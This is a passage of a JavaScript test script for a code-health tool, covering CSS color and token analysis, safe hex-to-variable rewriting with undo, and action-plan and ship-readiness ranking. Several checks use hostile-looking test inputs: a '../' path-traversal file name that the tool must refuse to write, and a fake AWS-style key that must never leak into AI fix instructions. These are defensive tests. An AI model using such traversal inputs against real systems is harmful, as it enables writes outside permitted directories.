    return 'scanIgnore: *.ext/anchor/dir-slash/negation/dedup; e2e unignored id_rsa → high leak, .gitignore clears it, .env deduped'
  })

  await step('Design Review: palette, hardcoded-vs-token, near-duplicate colors, minified CSS', async () => {
    const dz = require(path.join(WORKDIR, 'main', 'design.js'))
    const dproj = path.join(WORKDIR, 'designproj', 'src')
    fs.mkdirSync(dproj, { recursive: true })
    fs.writeFileSync(path.join(dproj, 'styles.css'),
      ':root{--brand:#3b82f6;--shadow:0 1px 2px #112233}\n/* gold accent planned */\n.a{color:#3b82f6;padding:12px;font-size:14px;width:99px}\n.b{color:#3b82fa;margin:8px}\n.c{color:var(--brand);gap:16px}\n')
    // A minified single-line CSS must still be analyzed (full-content scan, not per-line).
    fs.writeFileSync(path.join(dproj, 'min.css'), '.x{background:rgb(59,130,246)}.y{border-color:#EF4444}')
    // Wave 8: hsl() + named colors, with decoys that must NOT be matched.
    // hsl(120,60%,50%) → #33cc33 (a UNIQUE hex not otherwise in the palette).
    fs.writeFileSync(path.join(dproj, 'named.css'),
      '.h{color:hsl(120,60%,50%)}\n.r{color:red}\n.red{color:pink}\n:root{--red:1}\n.t{background:transparent}\n')
    // HTML prose must NOT be scanned for named colors (common English words).
    fs.writeFileSync(path.join(dproj, 'prose.html'), '<p>The sky is blue and roses are red.</p>\n')
    // Wave 10: modern hsl — turn/rad/grad hue units + slash-alpha all describe h=90 →
    // the SAME unique #669933 (s/l chosen so every channel is an integer, off the .5 rounding
    // cusp), so a project using any modern color syntax is read completely.
    // .bad seeds MALFORMED hsl (a bare "." hue): [\d.]+ matches it but parseFloat is NaN — it
    // must be REJECTED (no "#..NaN" corrupt color), while the valid leading-dot ".25turn" works.
    fs.writeFileSync(path.join(dproj, 'modern.css'),
      '.m1{color:hsl(0.25turn 50% 40%)}\n.m2{color:hsl(1.5708rad 50% 40%)}\n.m3{color:hsl(100grad 50% 40%)}\n.m4{border-color:hsl(90 50% 40% / .5)}\n.bad{color:hsl(. 50% 40%)}\n')
    const rev = dz.designReview(path.join(WORKDIR, 'designproj'))
    if (rev.filesScanned < 2) throw new Error('style files not scanned: ' + rev.filesScanned)
    if (!rev.palette.some((c) => c.value === '#3b82f6')) throw new Error('palette missing #3b82f6: ' + JSON.stringify(rev.palette))
    // rgb(59,130,246) [min.css] normalizes to #3b82f6 → SAME palette entry as the hex (higher count).
    const brand = rev.palette.find((c) => c.value === '#3b82f6')
    if (!brand || !brand.isToken || brand.count < 3) throw new Error('#3b82f6 token/collapse wrong: ' + JSON.stringify(brand))
    // #ef4444 comes ONLY from the minified file → proves minified extraction.
    if (!rev.palette.some((c) => c.value === '#ef4444')) throw new Error('minified color #ef4444 not extracted: ' + JSON.stringify(rev.palette.map((c) => c.value)))
    // A color inside a multi-value custom property (--shadow: … #112233) is a TOKEN, not hardcoded.
    const shadow = rev.palette.find((c) => c.value === '#112233')
    if (!shadow || !shadow.isToken) throw new Error('multi-value token def color miscounted as hardcoded: ' + JSON.stringify(shadow))
    if (rev.tokensUsed < 1) throw new Error('var(--brand) not counted as a token use')
    if (rev.hardcodedColors < 1) throw new Error('hardcoded colors not counted')
    // #3b82f6 vs #3b82fa are near-duplicates (RGB distance 4).
    if (!rev.nearDuplicates.some((p) => (p.a === '#3b82f6' && p.b === '#3b82fa') || (p.a === '#3b82fa' && p.b === '#3b82f6'))) throw new Error('near-duplicate not detected: ' + JSON.stringify(rev.nearDuplicates))
    if (!rev.spacingScale.includes(12) || !rev.spacingScale.includes(8) || !rev.spacingScale.includes(16)) throw new Error('spacing scale wrong: ' + JSON.stringify(rev.spacingScale))
    // width:99px is NOT a spacing property → must not pollute the spacing scale.
    if (rev.spacingScale.includes(99)) throw new Error('non-spacing px (width) leaked into spacing scale: ' + JSON.stringify(rev.spacingScale))
    if (!rev.fontSizeScale.includes(14)) throw new Error('font-size scale wrong: ' + JSON.stringify(rev.fontSizeScale))
    // Wave 8: named color `red` (in a CSS value) is captured as #ff0000.
    if (!rev.palette.some((c) => c.value === '#ff0000')) throw new Error('named color red not extracted: ' + JSON.stringify(rev.palette.map((c) => c.value)))
    // hsl(120,60%,50%) converts to the UNIQUE #33cc33 (proves conversion, not masked by a hex).
    if (!rev.palette.some((c) => c.value === '#33cc33')) throw new Error('hsl → #33cc33 conversion missing: ' + JSON.stringify(rev.palette.map((c) => c.value)))
    // Wave 10: turn/rad/grad hue units + slash-alpha (all h=90) fold to the UNIQUE #669933, count 4.
    const modern = rev.palette.find((c) => c.value === '#669933')
    if (!modern) throw new Error('hsl turn/rad/grad → #669933 missing: ' + JSON.stringify(rev.palette.map((c) => c.value)))
    if (modern.count !== 4) throw new Error('turn/rad/grad/slash-alpha should all normalize to #669933 (count 4): ' + JSON.stringify(modern))
    // Malformed hsl(. …) must be rejected — no NaN-bearing color ever enters the palette.
    if (rev.palette.some((c) => /NaN/i.test(c.value))) throw new Error('malformed hsl leaked a NaN color: ' + JSON.stringify(rev.palette.map((c) => c.value)))
    if (!rev.palette.some((c) => c.value === '#ffc0cb')) throw new Error('value pink not captured') // .red{color:pink} → pink IS a value
    // Decoys/false-positives that must NOT create colors:
    if (rev.palette.find((c) => c.value === '#ff0000').count !== 1) throw new Error('decoy .red/--red wrongly counted as red: ' + JSON.stringify(rev.palette.find((c) => c.value === '#ff0000')))
    if (rev.palette.some((c) => c.value === '#ffd700')) throw new Error('a color word in a CSS COMMENT (gold) was counted')
    if (rev.palette.some((c) => c.value === '#0000ff')) throw new Error('a color word in HTML PROSE (blue) was counted')
    // Empty (no style files) degrades gracefully.
    const empty = path.join(WORKDIR, 'designempty')
    fs.mkdirSync(empty, { recursive: true })
    fs.writeFileSync(path.join(empty, 'readme.txt'), 'no styles here')
    const er = dz.designReview(empty)
    if (er.filesScanned !== 0 || !/No style files/.test(er.verdict)) throw new Error('empty design review not graceful: ' + JSON.stringify(er))
    return `palette+token+hardcoded+near-dup(${rev.nearDuplicates.length})+scales+hsl(deg/turn/rad/grad)+named; minified scanned; empty ok`
  })

  await step('Design tokens auto-extract: hardcoded colors → :root{} tokens; near-dups fold to one', async () => {
    const { extractTokens } = require(path.join(WORKDIR, 'shared', 'design-tokens.js'))
    // A near-duplicate pair (both hardcoded) must collapse into ONE token.
    const review = {
      ok: false, verdict: '', filesScanned: 3, hardcodedColors: 0, tokensUsed: 0, spacingScale: [], fontSizeScale: [],
      palette: [
        { value: '#3b82f6', count: 10, isToken: false }, // most-used hardcoded → --blue-400
        { value: '#3b82fa', count: 3, isToken: false }, // near-dup of #3b82f6 → folds in
        { value: '#ef4444', count: 5, isToken: false }, // 2nd group → --red-400
        { value: '#0ea5e9', count: 4, isToken: true } // a token already → EXCLUDED
      ],
      nearDuplicates: [{ a: '#3b82f6', b: '#3b82fa', distance: 4 }]
    }
    const out = extractTokens(review)
    if (!out.css.startsWith(':root {')) throw new Error('css not a :root block: ' + out.css)
    // Two groups: {#3b82f6 ∪ #3b82fa} and {#ef4444}. The token color = the rep (#0ea5e9 excluded).
    if (out.tokens.length !== 2) throw new Error('expected 2 tokens (near-dup folded, token excluded): ' + JSON.stringify(out.tokens))
    // Names are the color's own hue family + lightness step (usage-ranked order preserved).
    if (out.tokens[0].name !== 'blue-400' || out.tokens[0].value !== '#3b82f6') throw new Error('token 0 wrong: ' + JSON.stringify(out.tokens[0]))
    if (out.tokens[1].name !== 'red-400' || out.tokens[1].value !== '#ef4444') throw new Error('token 1 wrong: ' + JSON.stringify(out.tokens[1]))
    if (out.tokens.some((t) => t.value === '#0ea5e9')) throw new Error('an existing token color leaked into extraction')
    if (out.css.includes('#3b82fa')) throw new Error('near-duplicate not folded (both colors emitted)')
    if (!out.css.includes('--blue-400: #3b82f6') || !out.css.includes('--red-400: #ef4444')) throw new Error('css body wrong: ' + out.css)
    // Collision dedup: two DISTINCT (non-near-dup) blues both name to blue-400 → the 2nd
    // gets a numeric suffix so the :root block stays valid (no duplicate var name).
    const dedup = extractTokens({
      ...review,
      palette: [
        { value: '#3b82f6', count: 10, isToken: false },
        { value: '#5b8def', count: 8, isToken: false } // also blue-400, but NOT listed as a near-dup
      ],
      nearDuplicates: []
    })
    if (dedup.tokens.map((t) => t.name).join(',') !== 'blue-400,blue-400-2') throw new Error('collision not deduped: ' + JSON.stringify(dedup.tokens))
    if (new Set(dedup.tokens.map((t) => t.name)).size !== dedup.tokens.length) throw new Error('duplicate token idents emitted')
    // A fully-tokenized (or empty) review → nothing to extract.
    const none = extractTokens({ ...review, palette: [{ value: '#111', count: 1, isToken: true }], nearDuplicates: [] })
    if (none.tokens.length || none.css !== '') throw new Error('all-token review should extract nothing')
    return `2 tokens (near-dup folded, token excluded); hue-family names + collision dedup`
  })

  await step('apply-tokens: safe hex→var (8-digit/shorthand/comment/string/decl/var guards); undoable', async () => {
    const at = require(path.join(WORKDIR, 'main', 'apply-tokens.js'))
    const undo = require(path.join(WORKDIR, 'main', 'undo.js'))
    const proj = path.join(WORKDIR, 'applytokens')
    fs.mkdirSync(proj, { recursive: true })
    const tokens = [{ name: 'brand', value: '#3b82f6' }, { name: 'accent', value: '#ef4444' }]
    // Every guarded form below MUST be left untouched; only the 3 bare literals convert.
    const original =
      '.x{color:#3b82f6;background:#3b82f6aa;border:#39f}\n' + // hit(.x); 8-digit skip; 3-digit skip
      '.y{color:#EF4444}\n' + // hit(.y) — case-insensitive
      '/* keep #3b82f6 */ .z{color:#3b82f6}\n' + // comment skip; then hit(.z)
      '// scss line #3b82f6\n' + // line-comment skip
      ':root{--brand:#3b82f6}\n' + // token-def decl skip
      '.q::before{content:"#3b82f6"}\n' + // string skip
      '.w{color:var(--x, #3b82f6)}\n' // existing var() (fallback) skip
    fs.writeFileSync(path.join(proj, 'a.css'), original)
    fs.writeFileSync(path.join(proj, 'comp.vue'), '<style>.v{color:#3b82f6}</style>') // .vue is NOT a CSS file → excluded
    fs.mkdirSync(path.join(proj, 'sub'), { recursive: true })

    const plans = at.planApplyTokens(proj, tokens)
    if (plans.length !== 1 || plans[0].file !== 'a.css') throw new Error('only a.css should plan (vue excluded): ' + JSON.stringify(plans.map((p) => p.file)))
    // EXACTLY 3 — if any guard leaked (8-digit/3-digit/comment×2/decl/string/var) the count rises.
    if (plans[0].replacements !== 3) throw new Error('guard leak — expected 3 replacements, got ' + plans[0].replacements)
    if (!plans[0].diff.some((l) => l.kind === 'add' && /var\(--brand\)/.test(l.text))) throw new Error('diff missing the var(--brand) rewrite')

    // Apply to a.css (also the block target → one combined write = one snapshot).
    const before = undo.history().length
    const blockCss = ':root {\n  --brand: #3b82f6;\n  --accent: #ef4444;\n}'
    const res = at.applyTokens(proj, ['a.css'], tokens, blockCss, 'a.css')
    if (!res.ok || res.filesWritten !== 1) throw new Error('apply result wrong: ' + JSON.stringify(res))
    const after = fs.readFileSync(path.join(proj, 'a.css'), 'utf8')
    if (!after.startsWith(':root {\n  --brand: #3b82f6;')) throw new Error('token :root block not prepended')
    if ((after.match(/var\(--brand\)/g) || []).length !== 2) throw new Error('.x and .z should both be var(--brand)')
    if (!/var\(--accent\)/.test(after)) throw new Error('.y should be var(--accent)')
    // Guarded literals must survive verbatim in the rewritten file.
    for (const survivor of ['#3b82f6aa', '#39f', 'content:"#3b82f6"', 'var(--x, #3b82f6)']) {
      if (!after.includes(survivor)) throw new Error('a guarded literal was mangled: ' + survivor)
    }
    if (undo.history().length !== before + 1) throw new Error('apply should be ONE snapshot (one Undo), got ' + (undo.history().length - before))
    // Undoable: one revert restores the file byte-for-byte.
    undo.undoTo(before)
    if (fs.readFileSync(path.join(proj, 'a.css'), 'utf8') !== original) throw new Error('undo did not restore a.css byte-for-byte')
    return 'planApplyTokens: 3 safe hits (all guards held), vue excluded; applyTokens: block+var, one-snapshot undo'
  })

  await step('apply-tokens hardening: url(//) no longer over-masks; token-def survives; non-CSS/dup/traversal guarded', async () => {
    const at = require(path.join(WORKDIR, 'main', 'apply-tokens.js'))
    const proj = path.join(WORKDIR, 'applyhard')
    fs.mkdirSync(proj, { recursive: true })
    const tokens = [{ name: 'brand', value: '#3b82f6' }, { name: 'accent', value: '#ef4444' }]
    // A `//` inside an UNQUOTED url must not mask the color sharing its line (the review bug).
    fs.writeFileSync(path.join(proj, 'urls.css'),
      '.hero{background:url(//cdn.example.com/h.jpg) center,#3b82f6}\n' +
      '.d{background:url(data:image/png;base64,ab//cd),#ef4444}\n')
    // A hex in the token's OWN --decl value must be left alone even when a quoted string in that
    // value contains a `;` (else it becomes the self-referential --brand: var(--brand)).
    fs.writeFileSync(path.join(proj, 'decl.css'), ':root{--brand:"x;y" #3b82f6}\n')
    fs.writeFileSync(path.join(proj, 'app.js'), '.z{color:#3b82f6}') // non-CSS → never touched
    const plans = at.planApplyTokens(proj, tokens)
    const urls = plans.find((p) => p.file === 'urls.css')
    if (!urls || urls.replacements !== 2) throw new Error('url(//) over-mask regression — expected 2, got ' + (urls && urls.replacements))
    if (plans.some((p) => p.file === 'decl.css')) throw new Error('token-def hex wrongly planned for rewrite (self-reference risk)')
    if (plans.some((p) => p.file === 'app.js')) throw new Error('a non-CSS file was planned')

    // applyTokens: a DUPLICATED block-target file must prepend the :root block exactly once.
    const blockCss = ':root {\n  --brand: #3b82f6;\n  --accent: #ef4444;\n}'
    const dup = at.applyTokens(proj, ['urls.css', 'urls.css'], tokens, blockCss, 'urls.css')
    if (!dup.ok || dup.filesWritten !== 1) throw new Error('dedupe failed: ' + JSON.stringify(dup))
    const urlsAfter = fs.readFileSync(path.join(proj, 'urls.css'), 'utf8')
    if ((urlsAfter.match(/:root \{/g) || []).length !== 1) throw new Error('block prepended more than once')
    if ((urlsAfter.match(/var\(--brand\)/g) || []).length !== 1 || !/var\(--accent\)/.test(urlsAfter)) throw new Error('url-line colors not converted')

    // A non-CSS checkedFile and a traversal path must both be refused (no write).
    const evil = path.join(WORKDIR, 'evil-outside.css')
    fs.writeFileSync(evil, '.e{color:#3b82f6}')
    const guarded = at.applyTokens(proj, ['app.js', '../evil-outside.css'], tokens, '', '')
    if (guarded.filesWritten !== 0) throw new Error('non-CSS / traversal path was written: ' + JSON.stringify(guarded))
    if (fs.readFileSync(path.join(proj, 'app.js'), 'utf8') !== '.z{color:#3b82f6}') throw new Error('non-CSS app.js was mutated')
    if (fs.readFileSync(evil, 'utf8') !== '.e{color:#3b82f6}') throw new Error('traversal write escaped the project root')
    return 'url(//) converts; token-def + non-CSS + dup + traversal all guarded'
  })

  await step('apply-tokens beyond hex: rgb()/hsl()/3-digit fold to var; alpha forms left opaque-safe', async () => {
    const at = require(path.join(WORKDIR, 'main', 'apply-tokens.js'))
    const proj = path.join(WORKDIR, 'applybeyond')
    fs.mkdirSync(proj, { recursive: true })
    // rgb(59,130,246)=#3b82f6, hsl(90,50%,40%)=#669933 (integer channels), #3cf=#33ccff.
    const tokens = [{ name: 'brand', value: '#3b82f6' }, { name: 'green', value: '#669933' }, { name: 'ok', value: '#33ccff' }]
    const original =
      '.rgb{color:rgb(59,130,246)}\n' + // → var(--brand)
      '.hsl{color:hsl(90,50%,40%)}\n' + // → var(--green)
      '.short{color:#3cf}\n' + // 3-digit → var(--ok)
      '.a8{color:#3b82f6ff}\n' + // 8-hex alpha → SKIP
      '.rgba{color:rgba(59,130,246,0.5)}\n' + // rgba → SKIP
      '.rgb4{color:rgb(59,130,246,0.5)}\n' + // 4-arg comma rgb (alpha, NOT rgba) → SKIP
      '.slash{color:rgb(59 130 246 / .5)}\n' + // slash-alpha → SKIP
      '.h4{background:#3b8f}\n' // 4-hex → SKIP
    fs.writeFileSync(path.join(proj, 's.css'), original)
    const plans = at.planApplyTokens(proj, tokens)
    if (!plans[0] || plans[0].replacements !== 3) throw new Error('expected 3 non-hex/short folds, got ' + (plans[0] && plans[0].replacements))
    const res = at.applyTokens(proj, ['s.css'], tokens, '', '')
    if (!res.ok || res.filesWritten !== 1) throw new Error('apply failed: ' + JSON.stringify(res))
    const after = fs.readFileSync(path.join(proj, 's.css'), 'utf8')
    for (const v of ['var(--brand)', 'var(--green)', 'var(--ok)']) if (!after.includes(v)) throw new Error('missing fold: ' + v)
    // Every alpha-bearing literal must survive VERBATIM (normColor would have made it opaque).
    for (const survivor of ['#3b82f6ff', 'rgba(59,130,246,0.5)', 'rgb(59,130,246,0.5)', 'rgb(59 130 246 / .5)', '#3b8f']) {
      if (!after.includes(survivor)) throw new Error('an alpha literal was wrongly rewritten: ' + survivor)
    }
    if (/rgb\(59,130,246\)/.test(after)) throw new Error('opaque rgb() not folded')
    return 'rgb()/hsl()/3-digit fold to var; 8-hex/4-hex/rgba/hsla/slash-alpha all left opaque-safe'
  })

  await step('Fix-First Action Plan: ranks security>tests>debt>design; folds untested; drift needs baseline; empty→All clear', async () => {
    const { buildActionPlan, buildShipReadiness, fixInstruction, verifyFix, kindProblemCount, depInstallBreakers } = require(path.join(WORKDIR, 'shared', 'actionplan.js'))
    const empty = buildActionPlan({})
    if (empty.items.length || !/All clear/.test(empty.summary)) throw new Error('empty signals should be All clear: ' + JSON.stringify(empty))
    const plan = buildActionPlan({
      insight: { fileCount: 10, totalSymbols: 5, languages: {}, topImports: [], entryPoints: [], hasTests: false,
        debt: [
          { kind: 'untested', path: '(project)', detail: 'no tests' },
          { kind: 'oversized', path: 'src/big.js', detail: '800 lines' },
          { kind: 'todo', path: 'src/x.js', detail: '3 TODOs' }
        ] },
      security: { ok: false, verdict: 'bad', filesScanned: 3, findings: [{ severity: 'critical', file: 'a', line: 1, message: 'AWS key' }] },
      design: { ok: false, verdict: '', palette: [], hardcodedColors: 4, tokensUsed: 0, nearDuplicates: [], spacingScale: [], fontSizeScale: [], filesScanned: 2 },
      drift: { hasBaseline: false, capturedAt: null, partial: false, modules: { added: [], removed: [] }, edges: { added: [], removed: [] }, externalDeps: { added: [], removed: [] } }
    })
    const kinds = plan.items.map((i) => i.kind)
    if (plan.items[0].kind !== 'security' || plan.items[0].severity !== 'critical') throw new Error('critical security must rank first: ' + JSON.stringify(plan.items))
    if (kinds.filter((k) => k === 'tests').length !== 1) throw new Error('the (project) untested pseudo-row must fold to ONE tests item: ' + JSON.stringify(kinds))
    const debtIdx = kinds.indexOf('debt')
    const designIdx = kinds.indexOf('design')
    if (debtIdx < 0 || designIdx < 0 || debtIdx > designIdx) throw new Error('a medium debt item must sort above the low design nitpick: ' + JSON.stringify(kinds))
    if (kinds.includes('drift')) throw new Error('no drift item without a baseline: ' + JSON.stringify(kinds))
    if (!/critical/.test(plan.summary)) throw new Error('summary should flag critical: ' + plan.summary)
    const withDrift = buildActionPlan({ drift: { hasBaseline: true, capturedAt: 1, partial: false, modules: { added: [], removed: ['src/gone.js'] }, edges: { added: [], removed: [] }, externalDeps: { added: [], removed: [] } } })
    if (!withDrift.items.some((i) => i.kind === 'drift')) throw new Error('a baseline + a removal should yield a drift item')
    // A fully-tokenized project (0 hardcoded) with a near-dup TOKEN pair must NOT read "0 hardcoded colors".
    const dz = buildActionPlan({ design: { ok: false, verdict: '', palette: [], hardcodedColors: 0, tokensUsed: 3, nearDuplicates: [{ a: '#ff0000', b: '#ff0001', distance: 1 }], spacingScale: [], fontSizeScale: [], filesScanned: 1 } })
    const di = dz.items.find((i) => i.kind === 'design')
    if (!di || /0 hardcoded/.test(di.detail)) throw new Error('design item must not say "0 hardcoded colors": ' + JSON.stringify(di))
    // Fix with AI: a security instruction names the file:line ONLY — never the finding message (Secret Handling Protocol).
    const instr = fixInstruction({ severity: 'critical', kind: 'security', title: 'Fix 1 security issue', detail: '1 critical.' },
      { security: { ok: false, verdict: '', filesScanned: 1, findings: [{ severity: 'critical', file: 'src/config.ts', line: 3, message: 'AWS key AKIAXXSECRETVAL hardcoded' }] } })
    if (!/src\/config\.ts:3/.test(instr)) throw new Error('fix instruction must name the file:line: ' + instr)
    if (/AKIAXXSECRETVAL/.test(instr)) throw new Error('fix instruction LEAKED a secret value from the finding message: ' + instr)
    // debt uses its own detail (no signals); empty signals + drift never throw.
    if (!/debt/i.test(fixInstruction({ severity: 'medium', kind: 'debt', title: 'Clean up code debt', detail: '2 oversized files.' }))) throw new Error('debt instruction wrong')
    // A debt row about ONE file (the Fragile-files watchlist) must seed a single-file instruction —
    // never the project-wide "remove unused/dead files" refactor, which from one click would let the
    // agent delete files the user never looked at.
    const oneFile = fixInstruction({ severity: 'medium', kind: 'debt', title: 'Clean up src/utils/format.ts', detail: 'todo.', file: 'src/utils/format.ts' })
    if (!oneFile.includes('src/utils/format.ts')) throw new Error('a per-file debt instruction must NAME the file: ' + oneFile)
    if (/remove unused|dead files/i.test(oneFile)) throw new Error('a per-file debt instruction must not order a project-wide delete: ' + oneFile)
    if (!/not change or delete any other file/i.test(oneFile)) throw new Error('a per-file debt instruction must fence the agent to that file: ' + oneFile)
    if (fixInstruction({ severity: 'medium', kind: 'debt', title: 'Clean up code debt', detail: '2 oversized files.' }).includes('single file')) throw new Error('a plan-level debt item (no file) must keep the project-wide instruction')
    if (typeof fixInstruction({ severity: 'medium', kind: 'drift', title: 'Review architecture drift', detail: '1 removed.' }) !== 'string') throw new Error('drift fallback must be a string')
    // Wave 18: Dependency Health folds into the ONE plan. A phantom / wildcard is an install-breaker →
    // a HIGH deps item ranked above debt/design; kindProblemCount counts ONLY install-breakers.
    const depRep = { ok: false, verdict: '', depCount: 5, hasLockfile: true, findings: [
      { severity: 'medium', kind: 'phantom', package: 'left-pad', message: 'imported but not declared' },
      { severity: 'high', kind: 'unpinned', package: 'react', message: 'wildcard' },
      { severity: 'low', kind: 'unused', package: 'lodash', message: 'never imported' }
    ] }
    const depHigh = buildActionPlan({ dependency: depRep, insight: { fileCount: 10, totalSymbols: 5, languages: {}, topImports: [], entryPoints: [], hasTests: true, debt: [{ kind: 'oversized', path: 'a', detail: '' }] }, design: { ok: false, verdict: '', palette: [], hardcodedColors: 2, tokensUsed: 0, nearDuplicates: [], spacingScale: [], fontSizeScale: [], filesScanned: 1 } })
    const dk = depHigh.items.map((i) => i.kind)
    const depItem = depHigh.items.find((i) => i.kind === 'deps')
    if (!depItem || depItem.severity !== 'high') throw new Error('a phantom/wildcard must yield a HIGH deps item: ' + JSON.stringify(depItem))
    if (dk.indexOf('deps') > dk.indexOf('debt') || dk.indexOf('deps') > dk.indexOf('design')) throw new Error('a high deps item must rank above debt/design: ' + JSON.stringify(dk))
    // Review fix: kindProblemCount('deps') counts ALL findings (so a lockfile/tidy fix reads "Fixed", not
    // a spurious "No change") — while depInstallBreakers stays = phantom + high-unpinned for severity/ship-red.
    if (kindProblemCount('deps', { dependency: depRep }) !== 3) throw new Error('deps count = ALL findings (phantom+wildcard+unused=3): ' + kindProblemCount('deps', { dependency: depRep }))
    if (depInstallBreakers(depRep).length !== 2) throw new Error('depInstallBreakers = phantom + high-unpinned (2)')
    // A no-lockfile item verifies correctly: before=1 (all findings) → after 0 = "Fixed", not "No change".
    if (kindProblemCount('deps', { dependency: { ok: false, verdict: '', depCount: 3, hasLockfile: false, findings: [{ severity: 'medium', kind: 'no-lockfile', package: '(project)', message: 'x' }] } }) !== 1) throw new Error('a no-lockfile item must count as 1 so Fix-Verify can read "Fixed"')
    // low-only report → a low deps item; no-lockfile → medium; null/clean → NO deps item (never a false clean bill).
    const lowItem = buildActionPlan({ dependency: { ok: false, verdict: '', depCount: 3, hasLockfile: true, findings: [{ severity: 'low', kind: 'unused', package: 'lodash', message: 'x' }, { severity: 'low', kind: 'heavyweight', package: 'moment', message: 'y' }] } }).items.find((i) => i.kind === 'deps')
    if (!lowItem || lowItem.severity !== 'low') throw new Error('a low-only dep report → a low deps item: ' + JSON.stringify(lowItem))
    const medItem = buildActionPlan({ dependency: { ok: false, verdict: '', depCount: 3, hasLockfile: false, findings: [{ severity: 'medium', kind: 'no-lockfile', package: '(project)', message: 'x' }] } }).items.find((i) => i.kind === 'deps')
    if (!medItem || medItem.severity !== 'medium') throw new Error('a no-lockfile report → a medium deps item: ' + JSON.stringify(medItem))
    if (buildActionPlan({ dependency: null }).items.some((i) => i.kind === 'deps')) throw new Error('null dependency must add NO deps item')
    if (buildActionPlan({ dependency: { ok: true, verdict: '', depCount: 3, hasLockfile: true, findings: [] } }).items.some((i) => i.kind === 'deps')) throw new Error('a clean dep report must add NO deps item')
    const depInstr = fixInstruction({ severity: 'high', kind: 'deps', title: 'Fix missing or loose packages', detail: '' })
    if (!/missing/i.test(depInstr) || !/pin/i.test(depInstr)) throw new Error('deps (breaker) instruction must mention missing + pin: ' + depInstr)
    // Review fix: the lockfile + tidy variants get their OWN instruction, not the missing-packages text.
    const lockInstr = fixInstruction({ severity: 'medium', kind: 'deps', title: 'Add a lockfile', detail: '' })
    if (!/lockfile/i.test(lockInstr) || /missing from package\.json/i.test(lockInstr)) throw new Error('lockfile instruction must be about generating a lockfile: ' + lockInstr)
    const tidyInstr = fixInstruction({ severity: 'low', kind: 'deps', title: 'Tidy the dependencies', detail: '' })
    if (!/unused|heavyweight/i.test(tidyInstr) || /pin any wildcard/i.test(tidyInstr)) throw new Error('tidy instruction must be about removing unused/heavy deps: ' + tidyInstr)
    if (verifyFix('deps', 2, 0).status !== 'fixed' || !/package problems → 0/.test(verifyFix('deps', 2, 0).headline)) throw new Error('verifyFix(deps) must read fixed with the deps noun: ' + verifyFix('deps', 2, 0).headline)
    // Wave 18: Ship-Readiness — one honest traffic light over the plan.
    const cleanSec = { ok: true, verdict: '', filesScanned: 3, findings: [] }
    // GREEN only when the plan is EMPTY and the key checks HAVE run (security not null).
    const green = buildShipReadiness(buildActionPlan({ security: cleanSec, insight: { fileCount: 5, totalSymbols: 1, languages: {}, topImports: [], entryPoints: [], hasTests: true, debt: [] } }), { security: cleanSec, insight: { fileCount: 5, totalSymbols: 1, languages: {}, topImports: [], entryPoints: [], hasTests: true, debt: [] } })
    if (green.band !== 'green' || green.topBlocker !== null) throw new Error('an empty plan with checks run must be GREEN: ' + JSON.stringify(green))
    // A critical security item → RED, topBlocker is the security item.
    const secSig = { security: { ok: false, verdict: '', filesScanned: 1, findings: [{ severity: 'critical', file: 'a', line: 1, message: 'AKIAXX' }] } }
    const red = buildShipReadiness(buildActionPlan(secSig), secSig)
    if (red.band !== 'red' || red.topBlocker?.kind !== 'security') throw new Error('a critical security item must be RED with a security top blocker: ' + JSON.stringify(red))
    if (/AKIAXX/.test(red.verdict)) throw new Error('ship verdict must be count/kind-only, never a leaked value')
    // A dependency install-breaker (phantom) with clean security → still RED.
    const depSig = { security: cleanSec, dependency: depRep }
    if (buildShipReadiness(buildActionPlan(depSig), depSig).band !== 'red') throw new Error('a dependency install-breaker must be RED')
    // A null security signal (Gate not yet run) → NEVER green (incomplete), even with an empty plan.
    const unchecked = buildShipReadiness(buildActionPlan({}), {})
    if (unchecked.band === 'green' || !unchecked.incomplete) throw new Error('unscanned project must never be GREEN (incomplete): ' + JSON.stringify(unchecked))
    // Only a low design nit (checks run) → AMBER, not red/green.
    const designSig = { security: cleanSec, design: { ok: false, verdict: '', palette: [], hardcodedColors: 3, tokensUsed: 0, nearDuplicates: [], spacingScale: [], fontSizeScale: [], filesScanned: 1 } }
    if (buildShipReadiness(buildActionPlan(designSig), designSig).band !== 'amber') throw new Error('a low tidy-up with checks run must be AMBER')
    // Fix-Verify: verifyFix truth-table + COUNT-only headlines (never a finding value).
    if (verifyFix('security', 3, 0).status !== 'fixed' || !/3 security issues → 0/.test(verifyFix('security', 3, 0).headline)) throw new Error('3→0 must be fixed')
    if (verifyFix('security', 3, 1).status !== 'improved') throw new Error('3→1 must be improved')
    if (verifyFix('security', 3, 4).status !== 'worse' || !/Undo/.test(verifyFix('security', 3, 4).headline)) throw new Error('3→4 must be worse + Undo')
    if (verifyFix('security', 2, 2).status !== 'unchanged') throw new Error('2→2 must be unchanged')
    if (/AKIA|secret value|password:/i.test(verifyFix('security', 1, 0).headline)) throw new Error('verify headline must be count-only, no leaked value')
    if (!/partial view/i.test(verifyFix('security', 2, 0, true).headline)) throw new Error('partial project should soften the fixed verdict')
    // kindProblemCount mirrors the plan's per-kind counting.
    const sig = {
      security: { ok: false, verdict: '', filesScanned: 1, findings: [{ severity: 'critical', file: 'a', line: 1, message: 'x' }, { severity: 'high', file: 'b', line: 2, message: 'y' }] },
      design: { ok: false, verdict: '', palette: [], hardcodedColors: 3, tokensUsed: 0, nearDuplicates: [{ a: '#1', b: '#2', distance: 1 }], spacingScale: [], fontSizeScale: [], filesScanned: 1 },
      insight: { fileCount: 5, totalSymbols: 1, languages: {}, topImports: [], entryPoints: [], hasTests: false, debt: [{ kind: 'oversized', path: 'a', detail: '' }, { kind: 'untested', path: '(project)', detail: '' }] }
    }
    if (kindProblemCount('security', sig) !== 2) throw new Error('security count = findings.length')
    if (kindProblemCount('design', sig) !== 4) throw new Error('design count = hardcoded + near-dups (3+1)')
    if (kindProblemCount('debt', sig) !== 1) throw new Error('debt count excludes the untested pseudo-row')
    if (kindProblemCount('tests', sig) !== 1) throw new Error('tests count = 1 when hasTests false')
    return 'critical security ranks first; untested folds to one tests item; medium>low; drift only with baseline+removal; empty→All clear'
  })

  await step('Blast Radius: entry=high; importers counted from the graph; new file → low+partial (no throw)', async () => {
    const impact = require(path.join(WORKDIR, 'main', 'impact.js'))
    const indexMod = require(path.join(WORKDIR, 'main', 'index-service.js'))
    const bpr = path.join(WORKDIR, 'blastproj')
    fs.mkdirSync(path.join(bpr, 'src'), { recursive: true })
    fs.writeFileSync(path.join(bpr, 'package.json'), JSON.stringify({ name: 'blast' }))
    fs.writeFileSync(path.join(bpr, 'src/util.js'), 'function u() { return 1 }\nmodule.exports = { u }\n') // a symbol → indexed as a node
    fs.writeFileSync(path.join(bpr, 'src/config.js'), "const { u } = require('./util')\nfunction cfg() { return u() }\nmodule.exports = { cfg }\n")
